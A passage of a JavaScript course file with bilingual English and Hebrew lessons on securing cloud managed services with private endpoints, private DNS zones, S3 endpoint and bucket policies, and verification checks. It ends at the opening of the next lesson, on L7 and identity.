      `<p>ה-subnet של ה-data נראה בדיוק כמו שתכננת בשלב 2: אין default route, אין יציאה. ואז צוות האפליקציה מבקש דבר קטן אחד. ה-job שלהם צריך לכתוב קובץ ל-Storage account, והוא מקבל timeout. מישהו מציע להוסיף route ל-NAT "רק בשביל זה", וה-subnet שלא הגיע לשום מקום מגיע עכשיו לכל האינטרנט.</p>
<p>יש תשובה טובה יותר: להביא את השירות אליך, במקום לשלוח את ה-subnet החוצה אל השירות. בשלב הזה תלמד איך שירות מנוהל מקבל IP פרטי בתוך הרשת שלך, למה ה-DNS הוא החלק שבדרך כלל נשבר, ואיך מוודאים שהמסלול הפרטי מוביל רק ל-data שלך.</p>`
    ),
    analogy: T(
      "Your database-as-a-service is a shop on a busy public street. A private endpoint builds a private corridor from your office straight into the shop's back room, with its own door number inside your building. Private DNS changes the sign in your lobby so 'the shop' points to that corridor. Turning off public access bricks up the shop's street door. An endpoint policy is a rule on the corridor: it only leads to your own locker in that shop, not to anyone else's.",
      "ה-DB המנוהל שלך הוא חנות ברחוב ציבורי הומה. Private endpoint בונה מסדרון פרטי מהמשרד שלך ישר לחדר האחורי של החנות, עם מספר דלת משלו בתוך הבניין שלך. Private DNS מחליף את השלט בלובי כך ש'החנות' מפנה למסדרון הזה. כיבוי הגישה הציבורית סוגר בלבנים את דלת הרחוב של החנות. Endpoint policy הוא חוק על המסדרון: הוא מוביל רק ללוקר שלך בחנות, לא ללוקרים של אחרים."
    ),
    sections: [
      {
        h: T("The problem: managed services live on the internet", "הבעיה: שירותים מנוהלים חיים באינטרנט"),
        body: T(
          `<p>S3, a Storage account, Azure SQL, Key Vault, ECR: by default all of these are <strong>public endpoints</strong>, with names such as <code>mybucket.s3.eu-west-1.amazonaws.com</code> and <code>acme.blob.core.windows.net</code>. That's why the job timed out, and why the usual "fix" is a NAT route.</p>
<p>There is a problem in the other direction too. The service itself accepts connections from anywhere on the internet, protected only by credentials. A leaked storage key works from a laptop in another country.</p>
<p>Clouds offer three ways to fix it, from weakest to strongest. The question to ask about each one is in the last column:</p>
<table>
<tr><th>Option</th><th>How it works</th><th>Service still public?</th></tr>
<tr><td>IP firewall on the service</td><td>allow only your NAT IPs</td><td>yes, filtered by source IP</td></tr>
<tr><td>Service endpoints (Azure) / gateway endpoints (AWS S3, DynamoDB)</td><td>traffic from your subnet takes the provider backbone; the service can require "from this VNet / this endpoint"</td><td>the endpoint is still the public hostname and IP</td></tr>
<tr><td>Private endpoint / PrivateLink / PSC</td><td>a network interface with a private IP in <em>your</em> subnet, mapped to one specific resource</td><td>no, if you then disable public network access</td></tr>
</table>
<p>Only the last row lets you answer "no". The first two narrow down who may connect, but the door stays on the public street. So the rest of this lesson is about the third option.</p>`,
          `<p>כברירת מחדל, שירותים כמו S3, חשבון Storage או Key Vault, וגם ECR ומסד נתונים ב-Azure SQL, הם <strong>endpoints ציבוריים</strong>, עם שמות כמו <code>mybucket.s3.eu-west-1.amazonaws.com</code> או <code>acme.blob.core.windows.net</code>. בגלל זה ה-job קיבל timeout, ובגלל זה "התיקון" הרגיל הוא route ל-NAT.</p>
<p>יש בעיה גם בכיוון השני. השירות עצמו מקבל חיבורים מכל מקום באינטרנט, ומוגן רק על ידי credentials. מפתח storage שדלף עובד מלפטופ במדינה אחרת.</p>
<p>העננים מציעים שלוש דרכים לתקן את זה, מהחלשה לחזקה. השאלה שצריך לשאול על כל אחת נמצאת בעמודה האחרונה:</p>
<table>
<tr><th>אפשרות</th><th>איך זה עובד</th><th>השירות עדיין ציבורי?</th></tr>
<tr><td>IP firewall על השירות</td><td>לאפשר רק את כתובות ה-NAT שלך</td><td>כן, עם סינון לפי IP של המקור</td></tr>
<tr><td>Service endpoints (Azure) או gateway endpoints (AWS, ל-S3 ו-DynamoDB)</td><td>התעבורה מה-subnet שלך עוברת ב-backbone של הספק; השירות יכול לדרוש "רק מה-VNet הזה" או "רק מה-endpoint הזה"</td><td>ה-endpoint הוא עדיין ה-hostname וה-IP הציבוריים</td></tr>
<tr><td>Private endpoint, PrivateLink או PSC</td><td>ממשק רשת עם IP פרטי ב-subnet <em>שלך</em>, שממופה למשאב ספציפי אחד</td><td>לא, אם אחר כך מכבים את הגישה הציבורית</td></tr>
</table>
<p>רק השורה האחרונה מאפשרת לענות "לא". שתי הראשונות מצמצמות את מי שיכול להתחבר, אבל הדלת נשארת ברחוב הציבורי. לכן המשך השיעור עוסק באפשרות השלישית.</p>`
        )
      },
      {
        h: T("Private endpoints: the service gets an IP in your subnet", "Private endpoints: השירות מקבל IP ב-subnet שלך"),
        body: T(
          `<p>The idea is the same in every cloud: a network interface with a private IP appears in your subnet, and behind it stands the managed service. The names are different.</p>
<p>In <strong>AWS</strong>, <em>interface VPC endpoints</em> (powered by PrivateLink) create ENIs in your subnets for services like STS, ECR, KMS, Secrets Manager and SSM, and for third-party SaaS that publishes an endpoint service. They're billed per endpoint per AZ per hour plus per GB. S3 and DynamoDB also have <em>gateway endpoints</em>, which are free and work through a prefix list in the route table instead of an ENI.</p>
<p>In <strong>Azure</strong>, a <em>Private Endpoint</em> puts a NIC in your subnet for one specific resource and sub-resource, for example the storage account <code>acme</code> with the sub-resource <code>blob</code>. You then set the resource's <code>publicNetworkAccess</code> to <code>Disabled</code>. In <strong>GCP</strong>, <em>Private Service Connect</em> endpoints give Google APIs or a producer's service an internal IP in your VPC, and <em>Private Google Access</em> lets VMs without external IPs reach Google APIs.</p>
<p>Here are the AWS and Azure versions. Notice that the Azure example has two commands, and the second one is not optional:</p>
<pre># AWS: interface endpoint for Secrets Manager in the app subnets
aws ec2 create-vpc-endpoint --vpc-id vpc-0prod --vpc-endpoint-type Interface \\
  --service-name com.amazonaws.eu-west-1.secretsmanager \\
  --subnet-ids subnet-0app1a subnet-0app1b --security-group-ids sg-0endpoints \\
  --private-dns-enabled

# Azure: private endpoint for blob, then close the public door
az network private-endpoint create -g rg-prod -n pe-acme-blob \\
  --vnet-name vnet-prod --subnet snet-endpoints \\
  --private-connection-resource-id $(az storage account show -n acme -g rg-prod --query id -o tsv) \\
  --group-id blob --connection-name acme-blob
az storage account update -n acme -g rg-prod --public-network-access Disabled</pre>
<p>The first Azure command opens a private door. The last one closes the public door, and if you skip it, the leaked key still works from anywhere.</p>
<p>Interface endpoints have a <strong>security group</strong> too: allow 443 only from the app SG, not from the whole VPC.</p>
<p>The service now has a private IP. But your code doesn't connect to an IP. It connects to a name.</p>`,
          `<p>הרעיון זהה בכל ענן: ב-subnet שלך מופיע כרטיס רשת עם IP פרטי, ומאחוריו עומד השירות המנוהל. רק השמות שונים.</p>
<p>ב-<strong>AWS</strong>, רכיבים בשם <em>interface VPC endpoints</em> (מבוססים על PrivateLink) יוצרים ENIs ב-subnets שלך לשירותים כמו STS, ECR, KMS, Secrets Manager או SSM, ולספקי SaaS שמפרסמים endpoint service. החיוב הוא לכל endpoint, לכל AZ, לשעה, ועוד לכל GB. ל-S3 ול-DynamoDB יש גם <em>gateway endpoints</em>, שהם בחינם ועובדים דרך prefix list ב-route table במקום דרך ENI.</p>
<p>ב-<strong>Azure</strong>, רכיב בשם <em>Private Endpoint</em> שם NIC ב-subnet שלך עבור משאב ספציפי אחד ו-sub-resource שלו, למשל ה-storage account בשם <code>acme</code> עם ה-sub-resource <code>blob</code>. אחר כך קובעים את <code>publicNetworkAccess</code> של המשאב ל-<code>Disabled</code>. ב-<strong>GCP</strong>, ה-endpoints של <em>Private Service Connect</em> נותנים ל-Google APIs או לשירות של ספק IP פנימי ב-VPC שלך, ו-<em>Private Google Access</em> מאפשר ל-VMs בלי IP חיצוני להגיע ל-Google APIs.</p>
<p>הנה הגרסאות של AWS ושל Azure. שים לב שבדוגמה של Azure יש שתי פקודות, והשנייה היא חובה:</p>
<pre># AWS: interface endpoint for Secrets Manager in the app subnets
aws ec2 create-vpc-endpoint --vpc-id vpc-0prod --vpc-endpoint-type Interface \\
  --service-name com.amazonaws.eu-west-1.secretsmanager \\
  --subnet-ids subnet-0app1a subnet-0app1b --security-group-ids sg-0endpoints \\
  --private-dns-enabled

# Azure: private endpoint for blob, then close the public door
az network private-endpoint create -g rg-prod -n pe-acme-blob \\
  --vnet-name vnet-prod --subnet snet-endpoints \\
  --private-connection-resource-id $(az storage account show -n acme -g rg-prod --query id -o tsv) \\
  --group-id blob --connection-name acme-blob
az storage account update -n acme -g rg-prod --public-network-access Disabled</pre>
<p>הפקודה הראשונה של Azure פותחת דלת פרטית. האחרונה סוגרת את הדלת הציבורית, ואם מדלגים עליה, המפתח שדלף עדיין עובד מכל מקום.</p>
<p>גם ל-interface endpoints יש <strong>security group</strong>: לאפשר 443 רק מה-SG של האפליקציה, לא מכל ה-VPC.</p>
<p>עכשיו לשירות יש IP פרטי. אבל הקוד שלך לא מתחבר ל-IP. הוא מתחבר לשם.</p>`
        )
      },
      {
        h: T("Private DNS: the part that actually breaks", "Private DNS: החלק שבאמת נשבר"),
        body: T(
          `<p>And the name has to stay the same. Your code keeps using <code>acme.blob.core.windows.net</code>, because TLS certificates and SDKs expect it. So DNS must answer that name with the <strong>private</strong> IP inside your network and with the public IP outside. Azure does it with a chain of CNAMEs and a private DNS zone. Here is one question asked from two places:</p>
<pre># from the internet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
acme.privatelink.blob.core.windows.net  canonical name = blob.ams07prdstr02a.store.core.windows.net
Address: 20.60.x.x                       # public IP (and access is Disabled, so 403)

# from a VM in the linked VNet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
Address: 10.30.8.5                       # private endpoint NIC</pre>
<p>Both clients followed the same CNAME to the <code>privatelink</code> name, and then the answers split: a public address outside, <code>10.30.8.5</code> inside.</p>
<p>For the second answer you need a private DNS zone called <code>privatelink.blob.core.windows.net</code> with an A record for <code>acme</code>. The zone must be <strong>linked to every VNet</strong> that resolves the name, or to the hub VNet whose DNS resolver the spokes use. In AWS, <code>--private-dns-enabled</code> does the same for interface endpoints inside that VPC. Other VPCs and on-prem need Route 53 Resolver endpoints and rules.</p>
<blockquote>⚠️ Production tip: the most common private-endpoint incident is DNS, not networking. A spoke VNet isn't linked to the zone, an on-prem DNS server doesn't forward <code>privatelink.*</code> zones to the cloud resolver, or a developer's laptop on VPN resolves the public IP. The symptom is <code>403 AuthorizationFailure</code> or a timeout from some clients while others work. Always check <code>nslookup</code> from the failing client first.</blockquote>
<p>With DNS in place the traffic is private. But private from whom, and to whom?</p>`,
          `<p>והשם חייב להישאר אותו שם. הקוד שלך ממשיך להשתמש ב-<code>acme.blob.core.windows.net</code>, כי תעודות TLS ו-SDKs מצפים לו. לכן ה-DNS צריך לענות על השם הזה עם ה-IP <strong>הפרטי</strong> בתוך הרשת שלך, ועם ה-IP הציבורי מבחוץ. Azure עושה את זה עם שרשרת של CNAME ו-private DNS zone. הנה אותה שאלה, משני מקומות:</p>
<pre># from the internet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
acme.privatelink.blob.core.windows.net  canonical name = blob.ams07prdstr02a.store.core.windows.net
Address: 20.60.x.x                       # public IP (and access is Disabled, so 403)

# from a VM in the linked VNet
$ nslookup acme.blob.core.windows.net
acme.blob.core.windows.net  canonical name = acme.privatelink.blob.core.windows.net
Address: 10.30.8.5                       # private endpoint NIC</pre>
<p>שני ה-clients עברו באותו CNAME אל השם עם <code>privatelink</code>, ואז התשובות התפצלו: כתובת ציבורית מבחוץ, ו-<code>10.30.8.5</code> מבפנים.</p>
<p>בשביל התשובה השנייה צריך private DNS zone בשם <code>privatelink.blob.core.windows.net</code> עם רשומת A ל-<code>acme</code>. ה-zone חייב להיות <strong>מקושר לכל VNet</strong> שעושה resolve לשם, או ל-VNet של ה-hub, שה-spokes משתמשים ב-DNS resolver שלו. ב-AWS, הדגל <code>--private-dns-enabled</code> עושה את אותו דבר ל-interface endpoints בתוך אותו VPC. VPC-ים אחרים ו-on-prem צריכים Route 53 Resolver endpoints וחוקים.</p>
<blockquote>⚠️ טיפ לפרודקשן: התקלה הכי נפוצה עם private endpoints היא DNS, לא רשת. ה-VNet של spoke לא מקושר ל-zone, שרת DNS ב-on-prem לא מעביר את ה-zones של <code>privatelink.*</code> ל-resolver של הענן, או שלפטופ של מפתח על VPN מקבל את ה-IP הציבורי. הסימפטום הוא <code>403 AuthorizationFailure</code> או timeout אצל חלק מה-clients, כשאחרים עובדים. תמיד תתחיל עם <code>nslookup</code> מה-client שנכשל.</blockquote>
<p>כשה-DNS במקום, התעבורה פרטית. אבל פרטית ממי, ולאן?</p>`
        )
      },
      {
        h: T("Endpoint policies: private doesn't mean only yours", "Endpoint policies: פרטי לא אומר רק שלך"),
        body: T(
          `<p>A private path to S3 is a private path to <strong>all of S3</strong>, including an attacker's bucket. Somebody with stolen credentials inside your VPC can copy data out through your own endpoint, with no internet egress at all. To close it you need two policies, one for each direction. In the first, look at the condition on <code>aws:ResourceOrgID</code>. In the second, at <code>aws:SourceVpce</code>:</p>
<pre>// 1. VPC endpoint policy: this endpoint only reaches our org's buckets
{ "Statement": [{ "Effect": "Allow", "Principal": "*", "Action": "s3:*",
    "Resource": "*",
    "Condition": { "StringEquals": { "aws:ResourceOrgID": "o-a1b2c3d4e5" } } }] }

// 2. Bucket policy: this bucket is only reachable through our endpoint
{ "Statement": [{ "Effect": "Deny", "Principal": "*", "Action": "s3:*",
    "Resource": ["arn:aws:s3:::acme-prod-data", "arn:aws:s3:::acme-prod-data/*"],
    "Condition": { "StringNotEquals": { "aws:SourceVpce": "vpce-0a1b2c3d" } } }] }</pre>
<p>The first policy sits on the endpoint and says which buckets it leads to. The second sits on the bucket and says which endpoint it answers. Together these form a <strong>data perimeter</strong>: our identities, only our resources, only from our networks. In Azure the equivalents are disabling public access plus Azure Policy and, for storage, network security perimeters. In GCP it's VPC Service Controls.</p>
<p>Both policies can also block things you need. Image layers from ECR come from a bucket that AWS owns, not your org, so the endpoint policy needs an extra allow for <code>arn:aws:s3:::prod-REGION-starport-layer-bucket/*</code>.</p>
<blockquote>⚠️ A bucket policy that denies everything not from the endpoint also blocks the AWS console and your CI runners outside the VPC. Add explicit exceptions (e.g. <code>aws:PrincipalArn</code> of a break-glass role) before you apply it, or you will lock out yourself.</blockquote>
<p>That makes four things that must all be right: DNS, the private path, the public door, and the policy. Each one gets its own test.</p>`,
          `<p>מסלול פרטי ל-S3 הוא מסלול פרטי ל-<strong>כל S3</strong>, כולל ל-bucket של תוקף. מי שיש לו credentials גנובים בתוך ה-VPC שלך יכול להעתיק data החוצה דרך ה-endpoint שלך, בלי שום egress לאינטרנט. כדי לסגור את זה צריך שני policies, אחד לכל כיוון. בראשון, הסתכל על התנאי של <code>aws:ResourceOrgID</code>. בשני, על <code>aws:SourceVpce</code>:</p>
<pre>// 1. VPC endpoint policy: this endpoint only reaches our org's buckets
{ "Statement": [{ "Effect": "Allow", "Principal": "*", "Action": "s3:*",
    "Resource": "*",
    "Condition": { "StringEquals": { "aws:ResourceOrgID": "o-a1b2c3d4e5" } } }] }

// 2. Bucket policy: this bucket is only reachable through our endpoint
{ "Statement": [{ "Effect": "Deny", "Principal": "*", "Action": "s3:*",
    "Resource": ["arn:aws:s3:::acme-prod-data", "arn:aws:s3:::acme-prod-data/*"],
    "Condition": { "StringNotEquals": { "aws:SourceVpce": "vpce-0a1b2c3d" } } }] }</pre>
<p>ה-policy הראשון יושב על ה-endpoint ואומר לאילו buckets הוא מוביל. השני יושב על ה-bucket ואומר לאיזה endpoint הוא עונה. ביחד הם יוצרים <strong>data perimeter</strong>: רק הזהויות שלנו, רק למשאבים שלנו, רק מהרשתות שלנו. המקבילות ב-Azure הן כיבוי גישה ציבורית יחד עם Azure Policy, וב-storage גם network security perimeters. ב-GCP זה VPC Service Controls.</p>
<p>שני ה-policies יכולים גם לחסום דברים שאתה צריך. ה-layers של images מ-ECR מגיעים מ-bucket ששייך ל-AWS ולא לארגון שלך, ולכן ה-endpoint policy צריך עוד allow, ל-<code>arn:aws:s3:::prod-REGION-starport-layer-bucket/*</code>.</p>
<blockquote>⚠️ ה-bucket policy שחוסם כל מה שלא מגיע מה-endpoint חוסם גם את ה-console של AWS ואת ה-CI runners שלך שמחוץ ל-VPC. תוסיף חריגים מפורשים (למשל <code>aws:PrincipalArn</code> של role ל-break-glass) לפני שאתה מחיל אותו, אחרת תנעל את עצמך בחוץ.</blockquote>
<p>יש כאן ארבעה דברים שכולם חייבים להיות נכונים: ה-DNS, המסלול הפרטי, הדלת הציבורית וה-policy. לכל אחד יש בדיקה משלו.</p>`
        )
      },
      {
        h: T("Prove it: private inside, dead outside", "להוכיח שזה עובד: פרטי מבפנים, מת מבחוץ"),
        body: T(
          `<p>So there are four checks, two that must succeed and two that must fail. The third one you run from outside, on your laptop with the VPN off:</p>
<pre># 1. inside the VNet/VPC: the name resolves to a PRIVATE IP          MUST SUCCEED
$ dig +short acme.blob.core.windows.net
acme.privatelink.blob.core.windows.net.
10.30.8.5

# 2. inside: the request works over the private path                  MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code} %{remote_ip}\\n' \\
    "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
200 10.30.8.5

# 3. from the internet (your laptop, off VPN): public door is closed  MUST FAIL
$ curl -s -o /dev/null -w '%{http_code}\\n' "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
403                                  # AuthorizationFailure: public network access disabled

# 4. AWS: through our endpoint to a bucket outside our org             MUST FAIL
$ aws s3 cp s3://some-other-account-bucket/x.txt -
fatal error: An error occurred (403) when calling the HeadObject operation: Forbidden</pre>
<p>Check 1 proves DNS, 2 the private path, 3 the closed public door, and 4 the endpoint policy. For check 4 choose a bucket that you can read from outside the VPC, otherwise the 403 may come from the bucket and not from your endpoint. If check 2 shows a <em>public</em> <code>remote_ip</code>, the traffic isn't using the endpoint at all, so fix DNS before anything else.</p>
<p>Now the job from the opening can write its file, and the data subnet still has no route to the internet. Remember the order: give the service a private IP, make the normal name resolve to it, close the public door, and limit where the private path leads. If the DNS part was new to you, <a href="#/lesson/net-dns">the DNS lesson</a> explains CNAMEs and resolvers from the start.</p>
<p>So far every wall has decided by addresses. An allowed address can still send a forbidden request, and that's where <a href="#/lesson/iso-6-l7-and-identity">step 6, L7 and identity</a> comes in.</p>`,
          `<p>אז יש ארבע בדיקות, שתיים שחייבות להצליח ושתיים שחייבות להיכשל. את השלישית מריצים מבחוץ, מהלפטופ שלך כשה-VPN כבוי:</p>
<pre># 1. inside the VNet/VPC: the name resolves to a PRIVATE IP          MUST SUCCEED
$ dig +short acme.blob.core.windows.net
acme.privatelink.blob.core.windows.net.
10.30.8.5

# 2. inside: the request works over the private path                  MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code} %{remote_ip}\\n' \\
    "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
200 10.30.8.5

# 3. from the internet (your laptop, off VPN): public door is closed  MUST FAIL
$ curl -s -o /dev/null -w '%{http_code}\\n' "https://acme.blob.core.windows.net/health/ok.txt?$SAS"
403                                  # AuthorizationFailure: public network access disabled

# 4. AWS: through our endpoint to a bucket outside our org             MUST FAIL
$ aws s3 cp s3://some-other-account-bucket/x.txt -
fatal error: An error occurred (403) when calling the HeadObject operation: Forbidden</pre>
<p>בדיקה 1 מוכיחה את ה-DNS, בדיקה 2 את המסלול הפרטי, בדיקה 3 את הדלת הציבורית הסגורה, ובדיקה 4 את ה-endpoint policy. לבדיקה 4 בחר bucket שאתה כן יכול לקרוא מחוץ ל-VPC, אחרת ה-403 אולי מגיע מה-bucket ולא מה-endpoint שלך. אם בבדיקה 2 ה-<code>remote_ip</code> הוא <em>ציבורי</em>, התעבורה בכלל לא עוברת דרך ה-endpoint, אז קודם מתקנים את ה-DNS.</p>
<p>עכשיו ה-job מהפתיחה יכול לכתוב את הקובץ שלו, ול-subnet של ה-data עדיין אין route לאינטרנט. זכור את הסדר: לתת לשירות IP פרטי, לגרום לשם הרגיל להוביל אליו, לסגור את הדלת הציבורית, ולהגביל את המקום שאליו המסלול הפרטי מגיע. אם החלק של ה-DNS היה חדש לך, <a href="#/lesson/net-dns">השיעור על DNS</a> מסביר מהתחלה מה זה CNAME ומה עושה resolver.</p>
<p>עד עכשיו כל הקירות החליטו לפי כתובות. כתובת מותרת עדיין יכולה לשלוח בקשה אסורה, וכאן נכנס <a href="#/lesson/iso-6-l7-and-identity">שלב 6, על L7 וזהות</a>.</p>`
        )
      }
    ],
    diagram: `  VNet/VPC (no internet route)
  [app pod] --dns--> private zone privatelink.blob.core.windows.net
      |                 acme -> 10.30.8.5
      +--443--> [PE NIC 10.30.8.5] ==== provider backbone ====> [storage acct acme]
                                                                  publicNetworkAccess=Disabled
  laptop on internet --443--> acme.blob.core.windows.net (public IP) --> 403
  AWS: app -> vpce (policy: aws:ResourceOrgID = ours) -> S3; bucket policy: only aws:SourceVpce`,
    handsOn: [
      { cmd: "dig +short <account>.blob.core.windows.net   # or <service>.<region>.amazonaws.com", what: T("Run inside and outside the network. Inside must return a private IP via the privatelink CNAME; outside returns the public one.", "להריץ מבפנים ומבחוץ לרשת. מבפנים חייב לחזור IP פרטי דרך ה-CNAME של privatelink; מבחוץ חוזר ה-IP הציבורי.") },
      { cmd: "aws ec2 describe-vpc-endpoints --query 'VpcEndpoints[].[ServiceName,VpcEndpointType,PrivateDnsEnabled,State]' --output table", what: T("Inventory endpoints. Interface endpoints with PrivateDnsEnabled=false usually mean clients still use the public path.", "מלאי של endpoints. Interface endpoints עם PrivateDnsEnabled=false בדרך כלל אומרים שה-clients עדיין עוברים במסלול הציבורי.") },
      { cmd: "az storage account show -n acme -g rg-prod --query '{public:publicNetworkAccess,default:networkRuleSet.defaultAction}'", what: T("Check that the public door is closed: publicNetworkAccess Disabled (or at least defaultAction Deny).", "לבדוק שהדלת הציבורית סגורה: publicNetworkAccess במצב Disabled (או לפחות defaultAction במצב Deny).") },
      { cmd: "curl -s -o /dev/null -w '%{http_code} %{remote_ip}\\n' https://<service-host>/", what: T("The remote_ip tells you which path you really took: private endpoint IP or public IP.", "ה-remote_ip אומר לך באיזה מסלול באמת עברת: ה-IP של ה-private endpoint או IP ציבורי.") }
    ],
    mnemonic: T(
      "\"Endpoint, DNS, door, policy\": create the private endpoint, make DNS point to it, close the public door, and limit the endpoint to your own resources.",
      "\"Endpoint, DNS, דלת, policy\": יוצרים private endpoint, גורמים ל-DNS להצביע אליו, סוגרים את הדלת הציבורית, ומגבילים את ה-endpoint למשאבים שלך."
    ),
    pitfalls: [
      T("Creating a private endpoint but leaving public network access enabled. The service is still reachable from the internet with a leaked key.", "ליצור private endpoint ולהשאיר את הגישה הציבורית פתוחה. השירות עדיין נגיש מהאינטרנט עם מפתח שדלף."),
      T("Forgetting to link the privatelink DNS zone to every VNet (or forwarding from on-prem): some clients resolve the public IP and fail with 403 or timeouts.", "לשכוח לקשר את ה-DNS zone של privatelink לכל VNet (או את ה-forwarding מ-on-prem): חלק מה-clients מקבלים את ה-IP הציבורי ונכשלים עם 403 או timeouts."),
      T("No endpoint policy: the private path to S3 or Storage reaches any account's resources, which makes exfiltration through your own endpoint easy.", "בלי endpoint policy: המסלול הפרטי ל-S3 או ל-Storage מגיע למשאבים של כל account, וזה הופך הוצאת data דרך ה-endpoint שלך לקלה."),
      T("Thinking Azure service endpoints make the service private. The resource still has a public IP; only the source is restricted.", "לחשוב ש-service endpoints של Azure הופכים את השירות לפרטי. למשאב עדיין יש IP ציבורי; רק המקור מוגבל.")
    ],
    interview: [
      {
        q: T("Service endpoint vs private endpoint in Azure?", "Service endpoint מול private endpoint ב-Azure?"),
        a: T("A service endpoint keeps the service's public endpoint but routes your subnet's traffic over the backbone and lets the resource firewall allow that subnet. A private endpoint gives one specific resource a private IP in your VNet, works from peered VNets and on-prem, and lets you disable public access completely. For real isolation use private endpoints plus private DNS zones.", "Service endpoint משאיר את ה-endpoint הציבורי של השירות, אבל מנתב את התעבורה מה-subnet שלך דרך ה-backbone ומאפשר ל-firewall של המשאב להרשות את ה-subnet הזה. Private endpoint נותן למשאב ספציפי אחד IP פרטי ב-VNet שלך, עובד מ-VNets מחוברים ב-peering ומ-on-prem, ומאפשר לכבות גישה ציבורית לגמרי. לבידוד אמיתי משתמשים ב-private endpoints יחד עם private DNS zones.")
      },
      {
        q: T("Your pods in an isolated subnet need S3 and ECR. How without NAT?", "ה-Pod-ים שלך ב-subnet מבודד צריכים S3 ו-ECR. איך בלי NAT?"),
        a: T("S3 gateway endpoint (free, route table prefix list) with an endpoint policy restricted to our org or specific buckets, plus the AWS-owned bucket that holds ECR layers; interface endpoints for ecr.api, ecr.dkr and STS (for IRSA/Pod Identity) with private DNS on and an SG allowing 443 from the node SG. ECR image layers come from S3, so the gateway endpoint is required too. Then verify with curl that remote_ip is private and that the data subnet has no 0.0.0.0/0 route.", "Gateway endpoint ל-S3 (בחינם, דרך prefix list ב-route table) עם endpoint policy שמוגבל ל-org שלנו או ל-buckets ספציפיים, ובנוסף ל-bucket של AWS שמחזיק את ה-layers של ECR; interface endpoints ל-ecr.api, ל-ecr.dkr ול-STS (בשביל IRSA או Pod Identity), עם private DNS דלוק ו-SG שמרשה 443 מה-SG של ה-nodes. השכבות של ה-images ב-ECR מגיעות מ-S3, אז גם ה-gateway endpoint הכרחי. אחר כך מאמתים עם curl שה-remote_ip פרטי ושאין ל-subnet route ל-0.0.0.0/0.")
      }
    ],
    quiz: [
      {
        q: T("After creating an Azure private endpoint, VMs in a peered spoke VNet still get the public IP for the storage account. Why?", "אחרי שיצרת private endpoint ב-Azure, VMs ב-VNet של spoke שמחובר ב-peering עדיין מקבלים את ה-IP הציבורי של ה-storage account. למה?"),
        options: [T("Private endpoints don't work across peering", "Private endpoints לא עובדים דרך peering"), T("The privatelink private DNS zone isn't linked to the spoke VNet (or its DNS resolver)", "ה-private DNS zone של privatelink לא מקושר ל-VNet של ה-spoke (או ל-DNS resolver שלו)"), T("The storage account needs a restart", "צריך לעשות restart ל-storage account"), T("NSGs block DNS", "NSGs חוסמים DNS")],
        answer: 1,
        explain: T("Routing works over peering; DNS is the missing piece. Link the zone to the spoke or point the spoke at a hub resolver that has it.", "ה-routing עובד דרך peering; ה-DNS הוא החלק החסר. מקשרים את ה-zone ל-spoke, או מכוונים את ה-spoke ל-resolver ב-hub שיש לו את ה-zone.")
      },
      {
        q: T("Why add an endpoint policy to an S3 VPC endpoint?", "למה להוסיף endpoint policy ל-VPC endpoint של S3?"),
        options: [T("To make it faster", "כדי שיהיה מהיר יותר"), T("So the private path only reaches your own buckets, blocking exfiltration to other accounts", "כדי שהמסלול הפרטי יגיע רק ל-buckets שלך, ויחסום הוצאת data ל-accounts אחרים"), T("It's required for the endpoint to work", "זה הכרחי כדי שה-endpoint יעבוד"), T("To enable encryption", "כדי להפעיל הצפנה")],
        answer: 1,
        explain: T("Without it, the endpoint allows access to any bucket, including one an attacker owns.", "בלעדיו, ה-endpoint מאפשר גישה לכל bucket, כולל אחד שבבעלות התוקף.")
      },
      {
        q: T("Inside the VPC, curl to the service shows remote_ip 52.x.x.x. What does it mean?", "בתוך ה-VPC, curl לשירות מראה remote_ip בכתובת 52.x.x.x. מה זה אומר?"),
        options: [T("The private endpoint works", "ה-private endpoint עובד"), T("Traffic isn't using the private endpoint: DNS still resolves the public IP", "התעבורה לא עוברת דרך ה-private endpoint: ה-DNS עדיין מחזיר את ה-IP הציבורי"), T("It's the NAT gateway's IP", "זה ה-IP של ה-NAT gateway"), T("The endpoint has a public IP by design", "ל-endpoint יש IP ציבורי מעצם התכנון")],
        answer: 1,
        explain: T("A private endpoint answers on a private IP in your subnet. A public remote_ip means the client resolved and used the public endpoint.", "Private endpoint עונה על IP פרטי ב-subnet שלך. remote_ip ציבורי אומר שה-client קיבל מה-DNS את ה-endpoint הציבורי והשתמש בו.")
      }
    ],
    related: ["iso-2-l3-subnets-routing", "iso-7-egress", "net-dns", "net-vpc", "pr-network-isolation-deep"]
  });

  // ------------------------------------------------------------------ iso-6: L7 and identity
  INFRA.lessons.push({
    id: "iso-6-l7-and-identity",
    track: "networking",
    order: 146,
    icon: "🪪",
    level: 3,
    minutes: 16,
    title: T("Isolation step 6: L7 and identity (WAF, gateways, mTLS, mesh policy, zero trust)", "בידוד שלב 6: L7 וזהות (WAF, gateways, mTLS, policy ב-mesh, zero trust)"),
    tldr: T(
      "Below L7, isolation knows IPs and ports. At L7 it knows who is calling (a workload identity from an mTLS certificate, or a user from SSO) and what they ask for (method, path). Use a WAF and API gateway at the edge, mTLS with STRICT mode inside, AuthorizationPolicy per service on SPIFFE identities, and identity-aware proxies instead of VPNs for humans.",
      "מתחת ל-L7, הבידוד מכיר כתובות IP ו-ports. ב-L7 הוא יודע מי קורא (זהות של workload מתעודת mTLS, או משתמש מ-SSO) ומה הוא מבקש (method, path). משתמשים ב-WAF וב-API gateway בקצה, ב-mTLS במצב STRICT בפנים, ב-AuthorizationPolicy לכל שירות על זהויות SPIFFE, וב-identity-aware proxies במקום VPN לבני אדם."
    ),
    intro: T(
      `<p>The reports service was broken into last night. It runs in the same subnet as checkout, on the same nodes, and the ledger accepts connections from that subnet on port 8080. So when the attacker sends <code>POST /v1/transfers</code> from the reports Pod, every wall you've built in the previous steps looks at the packet, sees an allowed address and an allowed port, and lets it pass.</p>
<p>To stop this request, something has to ask who is calling and what they want to do. That is the subject of this step: filters at the edge, certificates between services, and access for people without a VPN. At the end you'll send the same request with the right identity and the wrong one, and get a 201 and a 403.</p>`,
